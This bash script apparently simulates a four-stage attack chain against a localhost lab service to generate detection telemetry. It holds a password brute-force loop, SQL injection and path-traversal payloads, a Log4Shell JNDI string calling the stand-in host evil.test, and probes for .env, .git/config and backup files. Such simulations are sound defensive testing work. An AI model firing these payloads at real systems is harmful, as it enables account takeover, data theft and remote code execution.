#!/usr/bin/env bash
set -euo pipefail
TARGET="http://127.0.0.1:8080"

echo "[attack 1/4] Credential brute force + compromise (T1110)..."
for pw in pass1 pass2 pass3 admin123 welcome1 letmein qwerty 123456; do
  curl -s -X POST "$TARGET/login" \
    -H "Content-Type: application/json" \
    -H "User-Agent: hydra-lab-sim/1.0" \
    -d "{\"username\":\"alice\",\"password\":\"$pw\"}" > /dev/null
done
curl -s -X POST "$TARGET/login" \
  -H "Content-Type: application/json" \
  -H "User-Agent: hydra-lab-sim/1.0" \
  -d '{"username":"alice","password":"LabPass2026!"}' > /dev/null

echo "[attack 2/4] SQLi & path-traversal web probes (T1190)..."
curl -s -G "$TARGET/search" --data-urlencode "q=' OR '1'='1" -H "User-Agent: sqlmap/1.8" > /dev/null
curl -s -G "$TARGET/search" --data-urlencode "q=UNION SELECT username,password FROM users--" -H "User-Agent: sqlmap/1.8" > /dev/null
curl -s -G "$TARGET/search" --data-urlencode "q=../../etc/passwd" -H "User-Agent: sqlmap/1.8" > /dev/null
curl -s -G "$TARGET/search" --data-urlencode "q=\${jndi:ldap://evil.test/a}" -H "User-Agent: sqlmap/1.8" > /dev/null

echo "[attack 3/4] Sensitive path reconnaissance (T1595)..."
for p in /admin /.env /.git/config /wp-login.php /backup.sql /actuator/env; do
  curl -s "$TARGET$p" -H "User-Agent: ffuf-lab-sim/1.0" > /dev/null
done

echo "[attack 4/4] Bulk data exfiltration spike (T1048)..."
curl -s "$TARGET/export?rows=2500" -H "User-Agent: curl-exfil-sim/1.0" > /dev/null

echo "[attack] Completed 4-stage simulated attack chain against $TARGET."
